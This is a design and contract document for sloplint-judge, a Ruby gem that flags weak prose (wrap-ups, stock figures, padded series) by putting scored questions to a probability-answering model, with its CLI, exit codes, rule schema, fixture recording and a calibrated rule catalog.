# sloplint-judge

A second gem in this repository, with sloplint's shape and a different kind of rule. sloplint's rules are regexes: offline, milliseconds, every note traceable to a pattern. sloplint-judge's rules are questions put to a System One model, one that answers typed questions about a piece of text with calibrated probabilities and never writes prose. A rule here is still data. What changes is that the "pattern" is a question the model can answer and a regex cannot: does this paragraph end on a summary, a moral or a hope, does this sentence tell the stated reader anything new, does it name a thing a reader could look up.

Everything else is sloplint's, used directly rather than copied: the note object, the paragraph break, the markdown blanker, the exit codes, the fixture discipline, the provenance rules. The judge depends on the sloplint gem. sloplint knows the judge by name and nothing more: `sloplint check --judge` tries to load it and says how to install it if that fails. The dependency points one way. This is the shape dspy.rb uses for its provider gems, and it is the whole plugin system: a lazy `require` behind one flag.

This document is the contract. Phase one is what the spike settled and what ships first. Phase two lists the open items with the test each one must pass before it is built.

## Installing it, and the key

```bash
gem install sloplint sloplint-judge     # or both in a Gemfile's :development group
sloplint-judge key set                  # the keychain tool prompts for the key, echo off
```

Ruby 3.3+ and sloplint 0.9 or later. Jev is in early access behind a waitlist: sign up at [typesafe.ai](https://typesafe.ai) and issue a key at [console.typesafe.ai](https://console.typesafe.ai/settings/keys) once you are through. `TYPESAFE_API_KEY` in the environment takes precedence over the keychain item; `sloplint-judge status` says which one was found, without reading it. "Where the key lives" below has what the keychain protects and what it does not, and "Backend adapter" has the rest of the environment.

Then either `sloplint check --judge FILE`, which merges the two catalogs into one set of notes, or `sloplint-judge check FILE` for these rules alone. The README covers the first; the CLI surface below covers the second.

## What it is and is not

sloplint-judge is not a detector. The spike asked the model whether a careful editor would suspect a language model wrote a sentence, and the answer was wrong in the same direction every time: edited human prose scored as the most machine-written set and current model prose as the least. Detection stays with sloplint, which separates the same sets tenfold with no network call. No rule in this catalog asks who wrote the text.

What the model can do is judge one quality of one unit of prose, in a way that spreads real human writing across levels for reasons a reader can name, and that ranks model prose below human prose in the registers tested. That is what the rules are built on.

## Terms

- **System One model.** A model that answers typed questions about a state object with probabilities and never writes text. Jev, from TypeSafe, is the first one. The adapter section says how another is plugged in.
- **noul.** A yes-or-no question answered with a probability.
- **choice.** One option from a fixed set, with a probability per option.
- **score.** An ordered set of levels, each described as a situation with examples, with a probability per level.
- **unit.** What a rule looks at: a paragraph, a sentence, or a heading with the section under it.
- **register.** Who the reader is, stated in words. Every question carries it, because the same sentence is news to one reader and filler to another.

## The one test for every rule

The bar has two halves, and they do different jobs. A rule ships when a reader shown a flagged unit agrees it should go, whoever wrote it. That is the fixtures: each rule's `examples_bad` must be sentences or paragraphs where a person would agree the flag is fair, and the flag has to be fair on its face, not fair because a model wrote it. Slop is bad writing, and a habit is not excused by being common in human prose; an opening that announces the topic is dead weight to the reader whether a model or a postdoc put it there. The other half, whether the thing flagged ranks current model prose below human prose in the registers the tool is for, is measured with the calibration script below, and it sets severity, not whether the rule exists. The rank statistic is taken over every unit, so a rule whose flag is rare barely moves it: most units sit on the clean side for both authors, and how surely they sit there decides the order. For such a rule the count of flagged units per side, which the script prints next to it, is the number the entry quotes. A rule that separates in every register on the list is a tell and carries `warning`. A rule that reverses in a register on the list, flagging human prose there more often than model prose, is a bad habit humans share, and it carries `info`, with the number printed in its entry, because an agent acting on every `warning` should be fixing what marks a draft as machine-written before it starts on what marks it as ordinary. A rule sits above `low` when its output in the engineering register (READMEs, design documents, incident reports, reference documentation) is worth reading: either most of what it flags is something a reader would cut or rewrite, whoever wrote it, or it misfires rarely and what it catches is grating enough that a dismissed flag costs less than a miss. A rule let in on the second condition words its note as a question, not a verdict. A rule's entry records how many hits were read and how many were fair.

"The registers the tool is for" is a closed list, because a rule that holds in one and reverses in another is a real finding about the rule, not noise: engineering prose (design documents, incident reports, reference documentation, standards), news, and academic abstracts. Forum comments are not on the list and are not calibrated. A rule whose flag is not fair on its face, one that measures genre or a reader's taste rather than something the reader would cut, does not ship however well it separates; `commitment` and `stake` went that way. A rule that reverses and whose hits were never read for fairness does not ship either; `order` is in the graveyard on those terms, and `redundancy` had its reading and turned out to measure a news convention.

"Current model prose" means the models people are drafting with now, not the models a public corpus happened to sample. The next section says why that distinction cost us a section.

## Calibration corpus: RAID and HAP-E, plus current models on their own titles

RAID is the standing corpus for both linters: eight domains of human prose written before language models, each title paired with model generations, fetched on demand and never committed. Its one gap is that the model side is GPT-4, llama-chat and mistral-chat, all sampled in 2023, and the rules are meant for the prose models write today. `script/calibrate generate MODEL` closes that gap in place: every RAID row carries the prompt its generation was written to, and the script writes a generation from a current model for each sampled prompt into `.corpus/raid/generated/MODEL/`, same domains, same titles, so the human pairing holds. The models are whatever is current when the script runs, named in the commit message that reports the numbers. Nothing generated is committed. `script/calibrate run` scores the first two paragraphs of three or more sentences in each text and their sentences, so a sentence tell that lives in one- and two-sentence paragraphs, which model news is mostly made of, is under-counted there; `check` sends those paragraphs to the sentence rules, and a rule whose numbers came from a scan of every sentence says so in its entry.

RAID has no opinion or essay writing, which is where the device and negation tics in this catalog live, so the `blogs` register reads from a second corpus instead: HAP-E, the Human-AI Parallel English Corpus (`browndw/human-ai-parallel-corpus` on Hugging Face, MIT). `script/calibrate fetch-hape` downloads it and writes `.corpus/hape/blogs.jsonl` and `.corpus/hape/blogs-chunk1.jsonl`, never committed. Each blog post is split into two chunks; every model side continues chunk 1 with the prompt "In the same style, tone, and diction of the following text, complete the next 500 words, generate exactly 500 words, and note that the text does not necessarily end after the generated words:" followed by the chunk, and the pairing `run` scores is that continuation against the human writer's own chunk 2, the same title continued twice. `script/calibrate generate MODEL --register blogs` writes a current model's continuation the same way, from chunk 1, into `.corpus/raid/generated/MODEL/blogs.jsonl` alongside the RAID-generated sides, so `run` and the gate treat it like any other register.

That is the whole calibration corpus. Earlier readings against Hacker News comments and IETF RFCs are retired: comments are not a register the tool is for, and RFCs paired against generated design documents were two genres, not a pair. The engineering register is not a calibration corpus, but it is where hits are read for the default-run gate in "The one test for every rule" above. RAID and HAP-E are the floor for false positives; the generated side is the evidence about current models.

## Packaging: two gems, one repository, one plugin

```
sloplint.gemspec              lib/sloplint/**  minus lib/sloplint/judge*   exe/sloplint
sloplint-judge.gemspec        lib/sloplint/judge.rb  lib/sloplint/judge/**   exe/sloplint-judge
                              add_dependency "sloplint", "~> 0.9"
```

Release order follows the dependency: `sloplint` 0.9.0 is pushed to rubygems.org first, and `sloplint-judge` 0.1.0 after it resolves there, since the judge gemspec requires `sloplint ~> 0.9` and a `gem install sloplint-judge` in between would fail. Each gem is built from the repository root, because both gemspecs resolve their file lists against the working directory.

The core gemspec's file glob rejects `lib/sloplint/judge*` and `exe/sloplint-judge`, so a plain `gem install sloplint` ships no judge code and no broken executable. The judge gemspec globs only its own tree and `docs/JUDGE.md`. Each gem has its own version file and its own CHANGELOG section, and `gem build` runs twice in CI.

The Claude Code plugin does not change shape. One marketplace entry, one `plugin.json`, plugin root at repository root, so both executables reach `lib/` with `require_relative` and the plugin cache has everything. A second marketplace entry pointing at the same root is a two-line change if anyone ever wants sloplint without the judge; a subdirectory plugin was ruled out because the plugin cache copies only that subdirectory, and the judge needs sloplint's code, not just its output.

Consequences for sloplint's own spec, applied in the same commit that adds the gemspec: the line "no plugin system (YAGNI)" goes, replaced by a sentence describing the lazy require; the offline promise reads "offline, unless `--judge`"; and exit 3 joins the contract for that flag only.

## CLI surface

Two ways in, one engine.

```
sloplint check --judge [check options] [paths...]
```

sloplint's own `check`, with the judge loaded when the flag is set. The load is `require "sloplint/judge"` through the load path. `exe/sloplint` puts its own `lib/` first, so from the plugin tree the judge files in that tree are found before any installed gem, and outside it the installed sloplint-judge gem is found. The rescue catches `LoadError` only when the missing path is the judge's own, prints "install the sloplint-judge gem", and exits 2. Otherwise the regex notes and the judge notes for each path are merged by line and emitted as one array.

The other `check` options apply to both linters, and each one costs something in `cli.rb`:

- Code is never linted: every check blanks code, HTML comments and URLs, and `--markdown` is still accepted and changes nothing. The text is blanked twice, once inside `Engine.scan` and once in the judge, because the engine keeps the raw source for each note's `context` window and a pre-blanked text would put runs of spaces where the code and URLs were.
- `--select` and `--ignore` take ids and categories from either catalog. Unknown-reference checking runs against the union of the two catalogs when `--judge` is set, and each linter is then handed only its own rules. This means the judge `Rule` answers `confidence` like sloplint's does; the rule model below says how.
- `--min-confidence low|medium|high` applies to both catalogs. The default, `low`, runs every rule and keeps every answer, the ones the model was unsure of included; those notes are places to look, not findings. `medium` leaves out the low-confidence rules and drops the answers in the low band. `high` runs only the high-confidence rules and keeps only the answers in the high band. Each request is asked once, at every level. `--strict` was removed: the default now does what it did.

That is a small change to how `cli.rb` validates and partitions rules and none to `engine.rb`. The regex engine never sees a judge rule.

```
sloplint-judge [GLOBAL] <command> [ARGS]

commands:
  check          scan paths (or stdin) and report judge notes only   [default command]
  compare A B    which of two passages a plain-prose editor keeps
  rules          list the judge's rule catalog (human or --json)
  explain ID     print one rule's question, levels, examples, and rationale
  version        print version

global options:
  -o, --output-format  full | json   (default: full)
  --backend NAME       which adapter to use (default: from SLOPLINT_JUDGE_BACKEND, else jev)
  --register TEXT      who reads the document; every question is asked on that reader's behalf
                       (default: "the reader this document is written for")

check options:
  paths ...            files to scan; "-" or no paths reads stdin
  --markdown           still accepted; changes nothing. Code, HTML comments and URLs are always
                       skipped, and furniture that needs a Markdown reading (front matter, indented
                       code, a lone HTML or code-span line) always drops.
  --select IDS         only run these rules (comma-separated ids or categories)
  --ignore IDS         skip these rules
  --min-confidence L   low (default), medium or high: report only notes at that confidence or above
                       (low-confidence notes are places to look, not findings)

compare options:
  --drift              also ask whether B changes what A says (sentence rewrites)
```

The judge's own executable exists for `compare`, `rules` and `explain`, which have no home in sloplint's CLI, and for running the judge alone. Its `check` takes paths the way sloplint's does, so `sloplint-judge draft.md` and `cat draft.md | sloplint-judge -o json -` both work.

`--register` and `--backend` are the two flags sloplint does not have, and `sloplint check --judge` accepts both. Every rule's question is written against a reader, and the default is the reader the tool is usually pointed at. The value is prose, not a code, so `--register "a newcomer reading the README"` works without a table to look it up in.

## Exit codes

sloplint's three, plus one.

| code | meaning |
|------|---------|
| 0    | ran, **no notes** |
| 1    | ran, **notes found** |
| 2    | bad arguments / usage error, empty input, judge gem not installed, judge not configured (no key, unknown backend name), or, for `sloplint-judge check` alone, a document with no prose for the judge to examine |
| 3    | backend failure: network down, non-200, malformed answer |

Exit 3 writes nothing to stdout, from either executable. Under `sloplint check --judge` that means the regex notes are withheld too: a caller that asked for both and got one would read it as a clean judge run, which is the one lie the exit codes exist to prevent. A caller that wants sloplint's notes regardless runs plain `sloplint check` and `sloplint-judge check` as two commands.

## Note (the diagnostic object)

Identical to sloplint's, field for field. One flagged unit = one Note. JSON output is an array of these, or an object keyed by path when several files are scanned, and whenever the judge ran it is wrapped: `{"notes": <that>, "judge": {"backend", "requests", ...token counts, "cost_usd"}}`. The judge costs money, so its output says what it spent; the same line goes to stderr for the human format. Jev returns token counts and no price, so the adapter computes the dollars from TypeSafe's public price: $42 per billion input tokens, output tokens free.

```json
{
  "path": "draft.md",
  "line": 40,
  "column": 30,
  "severity": "warning",
  "confidence": "high",
  "rule": "wrap-up",
  "category": "paragraph",
  "message": "Paragraph ends on a summary, a moral or a hope.",
  "excerpt": "Together, these factors make the migration worth the cost.",
  "context": "…rollback took four minutes. [Together, these factors make the migration worth the cost.]",
  "rationale": "A paragraph that closes on a summary of itself tells the reader nothing they did not have one sentence earlier. Human prose in this register closes on a fact or a consequence; model prose closes on a moral.",
  "suggestion": "Cut the last sentence, or end on the number."
}
```

The differences are in where the values come from, not in the shape.

- `severity` is fixed per rule, as in sloplint: what the construct costs the prose.
- `confidence` is the lower of two things: the rule's own `confidence`, fixed per rule as in sloplint, and the band the model's confidence for this answer falls in. At or above 0.7 is `high`. Between 0.5 and 0.7 is `medium`. Below 0.5 is `low`. An answer whose band is below `--min-confidence` is dropped, the way a sloplint rule below it is left out; at the default, `low`, every answer is kept. The rule's own confidence only caps what the note reports: a rule below `--min-confidence` runs only when `--select` names it by id, and then its notes come through at the rule's level. Where this document counts flags "at the confidence `check` reports", it means answers at 0.5 or above, what `--min-confidence medium` reports. The bands are provisional. They were measured on `compare`, where swapping the passage order gives a direct test of whether an answer holds (across 1,058 pairs, nothing at or above 0.7 flipped and below 0.5 one answer in nine did). A score question about one passage has no order to swap, so the bands for `check` are borrowed until the stability run in phase two measures them on the questions they gate.
- `line`, `column`, `excerpt` and `context` point at the unit. For a paragraph rule the excerpt is the sentence the rule is about (the last sentence for `wrap-up`, the first for `throat-clearing`, the whole paragraph for `particulars`) so that the note lands where the fix goes. `column` is the sentence's real start on its line, and `line` counts every line of the file as written: the splitter drops headings, bullets and table rows from what it hands the rules, but it keeps each sentence's byte offset into the original text, and the note is built from that offset the way sloplint's is from a match offset.
- `count` is never present. No rule counts.
- The raw probability vector is not on the note. A consumer that wants it runs `explain` for the levels and `check -o json` for every note, or uses the calibration script, which reports probabilities directly. Keeping the note shape identical to sloplint's is worth more than one extra field.

## Rule model

A rule is data. `rules.rb` holds an array of `Rule` objects built with `Data.define`:

```ruby
Rule = Data.define(
  :id, :category, :unit, :severity, :confidence, :question, :flag, :message, :suggestion,
  :examples_bad, :examples_ok, :rationale
)

RULES = [
  Rule.new(
    id:       "wrap-up",
    category: "paragraph",
    unit:     :paragraph,                  # :paragraph, :sentence or :heading
    severity: "warning",                   # error, warning, info -- cost to the prose
    confidence: "high",                    # high, medium, low -- ceiling on the note's confidence
    question: {
      type: "score",
      instructions: "How does this paragraph end, for %{register}?",
      criteria: [                          # ordered low to high; high is what the editor prefers
        { what: "It closes by restating what the paragraph already said, or by drawing a moral from it.",
          examples: ["In short, the migration paid for itself.", "This shows why careful planning matters."] },
        { what: "It closes on a transition, a question, or a promise of what comes next.",
          examples: ["The next section covers the rollback.", "Whether that holds under load is another matter."] },
        { what: "It closes on a fact, a number, or a consequence the reader did not have yet.",
          examples: ["Rollback took four minutes.", "Two of the three replicas never received the write."] }
      ]
    },
    flag:     { level: 0 },                # most likely level is 0 -> note
    message:  "Paragraph ends on a summary, a moral or a hope.",
    suggestion: "Cut the last sentence, or end on the number.",
    examples_bad: ["..."],                 # paragraphs the rule must flag
    examples_ok:  ["..."],                 # paragraphs it must not
    rationale: "..."
  ),
  # ...
]
```

`question` is the System One question, verbatim in the shape the adapter sends. `%{register}` is interpolated from `--register`. `flag` says which answer makes a note: `{ level: 0 }` for a score, which is the only question type a rule flags on today; a first noul rule adds `{ yes: true }` and the branch that reads it. There is no threshold on the probability itself, only on the most likely answer and the model's confidence, because a threshold is a number nobody can defend and the confidence gate already does the job. A tie between levels has no most likely answer and flags nothing.

`confidence` on the rule means what it means in sloplint, how likely a flag is a false positive, and it is a ceiling: a note's confidence is the lower of the rule's and the model's band for that answer. A rule at `medium` never produces a `high` note however sure the model is. `--select`, `--ignore` and `--min-confidence` work on judge rules exactly as they do on sloplint's.

The engine never grows a branch for a rule. If a rule needs logic, the question is wrong, not the engine. That is sloplint's rule and it holds harder here: a question the model cannot answer from the text in front of it is a question that should not be asked.

### Fixtures are recorded

`examples_bad` and `examples_ok` are pins against the model, and the most likely level must land on the flagged side or off it. The spec takes the model's usual answer, two draws that agree or a third to break the tie, because a fixture the model holds at low confidence flips about one draw in a hundred, and the suite has enough fixtures that one draw each would flip some fixture in almost every live or record run; a fixture the model has wrong still fails.

A plain `bundle exec rspec` replays those answers from `spec/fixtures/judge-recording.jsonl`. It makes no request and needs no key. The engine still splits the text, filters and draws as it does live; only the backend's answer comes from the file. Each line is one request of one fixture: the rule, the fixture text, a SHA-256 of the full request body the backend would send, and the answers in the order they were drawn. The digest covers the state, the model and the question with its instructions and criteria, so an edited question, a new register, a changed split or another model misses the recording, and the fixture fails with a message that says the recording is stale and how to re-record it.

One environment variable selects the mode:

- `SLOPLINT_JUDGE=live bundle exec rspec spec/judge/rules_spec.rb` asks the model and leaves the recording alone. Without a key it skips the fixtures and says so; that is not a pass.
- `SLOPLINT_JUDGE=record bundle exec rspec spec/judge/rules_spec.rb` asks the model and rewrites the recording for every fixture that ran. Add `-e <rule-id>` to re-record one rule and keep the rest. A full record costs about $0.02 and prints its cost. A new fixture has no answer until it is recorded.

A recording freezes one sample. A fixture the model holds near 50/50 passes or fails in replay on the draws that were recorded, not on the model's usual answer, so a recording made while a fixture is flaky hides that it is flaky. Re-record after a change to a rule, and run live before trusting a fixture that sits near the line.

Everything else in the suite (splitting, note assembly, the CLI, exit codes, the adapter's serialisation) runs offline against a fake backend that returns what it is told. A rule with no fixtures does not load.

Fixtures are synthetic, as in sloplint. No sentence read during calibration is pasted into the repository.

## Rule catalog (v1)

A number appears only where it decides something a reader can see in the rule: its severity, its confidence ceiling, or a caveat. It is the probability that a model unit scores higher than a human one in the same register; below 0.5 means the rule ranks model prose lower, which is what a rule is for. The full runs, with corpus sizes and the models on each side, are in the commit that added or last changed the rule.

### paragraph

Run on every paragraph of three or more sentences. One request per paragraph carries every paragraph question in the run, six by default.

- **particulars** (`warning`, `high`). How much of the paragraph is a fact, name, number, step or quote a reader could check: none of it, some of it, most of it. Flags at none. Ranks model prose lower in every register the tool is for, against 2023 models and current ones.
- **wrap-up** (`warning`, `high`). How the paragraph ends: restating, moralising or hoping, transition, or new fact. Flags at the first. The hope is the "despite these challenges, the future looks bright" closer, which names nothing and so tells the reader nothing new.
- **throat-clearing** (`info`, `high`). How the paragraph begins: a general announcement of the topic, a framing sentence, or a particular. Flags at announcement. Ranks model prose lower in news and engineering prose, and reverses in abstracts, where human authors open by announcing the paper: 0.59 against current models, 0.63 to 0.93 against 2023 ones. It ships because the flag is fair whoever wrote the paragraph, and it is `info` because the reversal is on the list.
- **self-narration** (`info`, `medium`). Whether the paragraph says something about its subject or signposts the document: most sentences tell the reader what the text will do, is doing or has done, or the paragraph carries facts, decisions, rules or events with at most one signpost. Two levels. Flags at signposting. `throat-clearing` is the first sentence only; this is the paragraph that is a table of contents in prose. The flag is rare, so the counts are the number: in 30 abstracts, 1 human paragraph against 32 for llama-chat, 4 for GPT-4 and 49 for Claude Sonnet 5; in news nothing on either side; in 34,000 words of READMEs and design documents nothing. The rank statistic sits at 0.45 to 0.78 in abstracts because human abstracts carry the one-sentence "in this paper we" signpost that does not flag, and `info` because abstracts and the introductions to standards signpost by convention.
- **promotional** (`warning`, `medium`). How the paragraph evaluates its subject: every evaluative word favorable with nothing measured and no drawback, or evaluation absent, measured, or with a cost in the same paragraph. Two levels. Flags at the first. The regex catalog's `puffery-words` sees the watch words, which age out with each model release; this is the paragraph that is positive without any of them. Ranks model prose lower in news (0.12 to 0.27) and abstracts (0.09 to 0.45); no human paragraph flagged in either register, against 7 to 17 of about 30 model paragraphs in news and 1 to 9 in abstracts. One hit in 34,000 words of READMEs and design documents, on a paragraph that was selling.
- **same-weight** (`info`, `low`). Whether the paragraph marks which of its sentences are facts, which are inferences and which are the writer's opinions: none marked, some marked, or all marked (or nothing to mark, because the paragraph is only facts, steps or events). Flags at none. Ranks model prose lower in news (0.26 to 0.38) and, against 2023 models, in abstracts (0.16 to 0.38); against Claude Sonnet 5 abstracts sit at 0.52. `low` because read against READMEs and design documents about one hit in six was fair, not more than half: a design document states its decisions in flat sentences on purpose and gives the reason a paragraph later.
- **set-piece** (`info`, `medium`). Whether any sentence in the paragraph makes its point through a device written as a line (a reversal or mirror, a slogan, a maxim, a coined figure, a payoff line) or every sentence states a fact, decision, step or event. Two levels. Flags at the device. A line in quotation marks written for someone to say, a script line or a tagline, counts; a quotation reporting what someone already said does not. It was added to send device sentences in otherwise plain paragraphs on to `device-before-claim` and `maxim`; every sentence now reaches the sentence rules, so it sends nothing on, and it stays for its own note. It reverses in news (0.56 to 0.73) and abstracts (0.53 to 0.90) and separates in blogs only against 2023 models (0.32, 0.43; 0.54 against Claude Sonnet 5), so it is `info`. The flag is rare in news and abstracts: news, 1 of 30 human paragraphs (a reported quote built as a mirror, which the quotation exception does not always catch) against 0 to 3 of 21 to 41 model paragraphs; abstracts, none on either side. In blogs it flags 18 of 30 human posts against 21 to 28 of 29 to 48 model ones; HAP-E posts have no paragraph breaks, so each is read as one paragraph of about 500 words, and read for fairness about 13 of the 18 human hits carry a real device.

### sentence

Run on every sentence of every paragraph, at every `--min-confidence`. A default run used to ask a triage question in each paragraph request and send a paragraph of three or more sentences on to the sentence rules only when that question or a paragraph rule flagged it. That saved a few cents per document and lost findings: a sentence in a paragraph it passed over was never asked, so a default run missed notes that a run of every rule made. One request per sentence carries every sentence question in the run, with the sentence's paragraph and its index in the state so the model sees the neighbours.

Earlier text. Each sentence request also carries `earlier`: the paragraphs above the sentence's paragraph under the same heading, as the model is shown them, so a question can ask whether the sentence says again what the reader was already told. It stops at the first heading above, ATX or setext, read from the copy with code blanked so a `#` comment in a code block is not a heading. It holds at most 1,500 characters of whole sentences, filled from the sentence nearest the target backwards, because every sentence request pays for it and an unbounded field grows with the square of a long section. A list item, a table cell and a callout get an empty field: a reference list repeats its own pattern on purpose, and read against gem READMEs 13 of the first 23 hits of `said-before` were a command list or a table doing that. On this document, 12,400 words, a default run went from 2,149,125 input tokens over 551 requests to 2,284,130 over 547, about 6 percent more, with `said-before` off.

- **stock-figure** (`warning`, `high`). The sentence uses a figure of speech that is stock, a figure that is the writer's own, or no figure. Flags at stock. A command or identifier in code, one of a set of options, verdicts, statuses or modes the paragraph lists together, or a term defined in the same paragraph, the defining sentence included, is read as a name the writer chose, not a figure, and the rest of the sentence is still judged; a lone bold phrase the paragraph never sets up as a name still counts. An idiom that tells who may decide, or that a decision was or was not made, through a borrowed scene or gesture counts as stock ("nobody upstairs would give it the nod"), but the mildest of these still pass, such as "who could make the call". A worn verb that the reader's field uses as the plain word for the act (owns the service, leads the rewrite, signs off on the budget) does not flag, and neither does a statement that people were physically present. The model reads the worn-verb exception loosely, so some mild stock phrases also pass. A figure inside a quotation that reports what someone said, or inside reported speech that gives their words in the writer's own (X said that ...), is theirs, not the writer's, and does not flag; a line the document writes for someone to say, a script line or a tagline, is the writer's and does. The suggestion asks the writer to try the literal words and keep the figure when they lose something, or when the reader's field uses the figure as the plain name for the thing: a stock figure is worth a look, not always a cut.
- **no-news** (`warning`, `high`). For the stated reader, the sentence explains what they already know, states what they could have guessed, or tells them something new. The explains-known level also catches a second-person sentence that reads the reader's own past actions or their own past words back to them: a fact they know because they did it or said it is not news, however specific it is. Flags at explains-known.
- **said-before** (`info`, `low`). Whether the stated reader has already been told what the sentence says, by a sentence in `earlier` (the text above its paragraph under the same heading) or before it in its paragraph. Three levels, and it flags at the first: a sentence above already makes the same claim and the target adds no fact, number, reason, condition or step, which counts when it says it in other words, sums it up, names what was already described by a name already used, or points back with again or as noted above; it refers back but adds something the reader did not have; or no sentence above makes its claim, or it makes no claim at all, a heading, label, caption, name, sign-off, greeting, question, exclamation or verbless fragment. The shape it was written for is a reorder: a definition moved above a history paragraph whose last sentence used to be where the term was first named. `wrap-up` reads a paragraph's last sentence against its own paragraph only; this reads any sentence against the text above it, bounded as "Earlier text" says, so a repeat from another section or from further back is out of its sight. The question before this one asked only whether the target told the reader something new, and its default run over the 101,000-word engineering sample made 42 hits, most of them headings, labels, captions, sign-offs and verbless fragments, which it read as saying nothing new. Giving "makes no claim" a place in the pass level, and "refers back but adds something" its own level, cut those, and on 200 random sentences of the same sample it flagged none in a default run. `low`: its default run over the same sample made 31 hits, and of 16 drawn at random the maintainer marked 5 slop, so most of what it flags is not something a reader would cut. The rank statistics measured for the earlier question (0.13 to 0.46 across news, abstracts and blogs, below 0.5 against every side) came from text whose human side has no paragraph breaks, so it never met a repeat across paragraphs; they were not measured again for this question.
- **names-nothing** (`warning`, `high`). The sentence names nothing, names a kind of thing, or names a thing a reader could look up. It is judged with its paragraph: a short label that the next sentence spells out does not flag, and a sentence flags when nothing in its paragraph makes its own claim checkable, even if the paragraph names other things. A sentence that reports the words a named or described person said, quoted or reported, does not flag: what they said is the particular. Flags at names-nothing. This is the concreteness dimension from the spike, renamed to say what the flag means.
- **ends-on-verdict** (`info`, `high`). The sentence ends on a verdict or moral, trails off on a qualifier, or ends on the fact that carries it. Flags at verdict.
- **trailing-gloss** (`info`, `medium`). The sentence ends on a comma and an -ing clause that interprets the fact before it (highlighting, reflecting, underscoring), or it does not: no such clause, or one that adds a fact or a consequence. Two levels, so the score is the probability of the gloss and nothing else. Flags at the first. The regex catalog's `trailing-significance-participle` sees a short list of verbs; this is the reading of what the clause does. Ranks model prose lower in abstracts (0.32 against Claude Sonnet 5, 0.42 to 0.47 against 2023 models) and higher in news (0.60 to 0.73), where human sentences carry more trailing clauses of every kind and so a little more gloss probability across the bulk that never flags; the flags themselves run the other way, 4 human sentences in 30 articles against 18 for GPT-4 and 8 for Claude Sonnet 5. `info` because of that reversal, `medium` because the question has two parts.
- **unnamed-authority** (`info`, `medium`). Who the sentence attributes its claim to: an authority the reader could not find and that speaks for nobody in particular (experts, studies, research, critics, pundits, many, some, it is widely believed) or what is simply "known" with no source nearby, or a named person, body, document or dataset, a source that speaks for a body and the register quotes by convention (officials, a spokesperson, the company, a court), prior work in an abstract, a known fact the sentence or its paragraph cites a source for, or the sentence's own voice. Two levels. Flags at the first. The regex catalog's `vague-attribution` sees three fixed frames; this is the reading of who is being cited. In news, at the confidence `check` reports, human sentences flag at 1 in 200 and model sentences at 4 to 5 in 100, most of them in the one- and two-sentence paragraphs model news is made of, which `script/calibrate` does not score; in abstracts neither side reaches 2 in 100, because prior work is let through. `info` because the human hits it does find ("it was widely believed", "as had been widely expected") are the convention at its loosest, not a fabrication.
- **stated-stakes** (`info`, `medium`). Whether a sentence that says something matters (crucial, vital, essential, key, matters) says why: it gives no fact, number or consequence, or it gives one, points to where it is, has it in the sentence right after, makes no importance claim (a rule, a requirement or a signpost is not one), or is quoted speech. Two levels. Flags at the first. On by default: read in the engineering register (a 25,000-word sample from each of four registers, code blanked), 13 of the 18 hits read were fair (READMEs 3 of 4, design documents 2 of 2, reference documentation 0 of 2, incident reports 8 of 10). It sits at `info` because human abstracts state the stakes of their problem by convention, 4 in 243 sentences against 4 in 163 for GPT-4. It sits on the same sentence as `ends-on-verdict` about one time in ten.
- **corrective-contrast** (`info`, `medium`). Whether the sentence is built as a contrast (not A but B, not just A, not only A but also B, less A than B, A rather than B) whose denied half denies nothing the reader held, so it only sets up the other half; or the denied half heads off a mistake the reader could make, names which of several specific things applies, or states a limit the reader needs; or there is no contrast. Two levels. Flags at the first. `positive-form` flags a claim made by denial wherever it sits; this asks whether the denied half denies anything a reader held, and it catches the not-only frames `positive-form` misses. On by default: in a default run over a 101,000-word sample of the engineering register, 7 of its 8 hits were fair (the one that was not: a concession before a reason). Its note asks whether a reader believed the denied half rather than ruling that nobody did, because the contrast grates when it is slop and a writer can dismiss the question in a second when it is not.
- **padded-series** (`info`, `medium`). Whether the sentence contains a pair, triple or series whose items say the same thing, or stack words of praise or feeling, where one would do; or has no pair or series; or a series of distinct things the content needs, or one thing given under its other names. Three levels, so a sentence with no series has its own answer and does not dilute the others. Flags at the first. The regex catalog's `rule-of-three` sees a fixed frame; this is the reading of whether the items differ. On by default: in a default run over a 101,000-word sample of the engineering register, 9 of its 11 hits were fair (the two that were not: a parenthetical adverb, and a phrase with no series).
- **mirrored-opposites** (`info`, `medium`). Whether the sentence sets an all-word against its negation (every and none, always and never, everywhere and nowhere) to join two different claims, or uses the pair to compare one thing across cases, or has no such pair. Three levels, so a sentence with no mirrored pair has its own answer and does not dilute the others. Flags at the first. A mirror that a named or described person already said, quoted or reported, is a fact about what they said and does not flag; a line the document writes for someone to say or print, a tagline or a script line, is the writer's and does. `corrective-contrast` reads a contrast for a half no reader held; this reads opposite words for two claims stitched together. On by default: the two-level question it replaced read a plain "X, but not Y" as a pair of opposites and made all its hits there; the three-level question flagged none of 200 random sentences, and made 1 hit in a default run over a 101,000-word sample of the engineering register, where the move is rare; the maintainer marked it fair. Admitted on the gate's second condition, so its note asks rather than rules. `info` because human prose uses the mirror too, in news more than model prose does.
- **positive-form** (`info`, `medium`). Whether the sentence makes its claim by saying what is or by saying what is not: the claim rests on a negative (a denial, a correction with not, rather than or instead of, nothing or nobody as subject or object, a verb that performs an absence such as publishes no or records nothing, a denial set up for the next sentence, an instruction not to do something, a choice already made that names the option turned down and gives no reason), or the claim is positive, or its negative sits outside the claim (a condition, a bound, a fixed name, a standard's MUST NOT, quoted or reported speech, or an assumption that says so and names the option it rules out, a decision or a design choice that names the option it rules out and gives its reason, or an instruction that sends the reader to another command or option for a case it names), or the absence is stated as a property of the thing (has no, there is no, without), whatever the thing is, or an expected behavior is denied on its own (does not retry), or a courtesy line releases the reader (no need to reply). Two levels. Flags at the first. Strunk and White's rule 15. The regex catalog's `not-x-but-y`, `isnt-x-its-y` and `not-nothing` see a few frames of this; this is the reading of where the negative sits. `info` because in news and abstracts human prose denies more often than model prose: at the confidence `check` reports, 20 of 584 human news sentences flagged against 0 to 4 per 100 on the model sides (2 of 67 for Claude Sonnet 5), and 12 of 243 human abstract sentences against 1 of 163 for GPT-4 and 6 of 240 for Claude Sonnet 5. Blogs is the one register where Claude Sonnet 5 denies more: 73 of 483 sentences against 106 of 964 human, 50 of 959 for GPT-4o and 90 of 966 for Llama 3 70B. The rank statistic sits at 0.42 to 0.60. It runs by default, though reference documentation states its limits as negatives: in 48,000 words of gem READMEs, measured before instructions that send the reader to another option and reasoned design choices passed, it flagged 47 sentences and 18 of them were fair, and most of the rest were a limit the reader needs (not supported, not encrypted, cannot be used with). It also flags an absence whose scope is named precisely enough to check ("Nobody on the team has reviewed the migration yet"), which a careful writer may fairly keep.
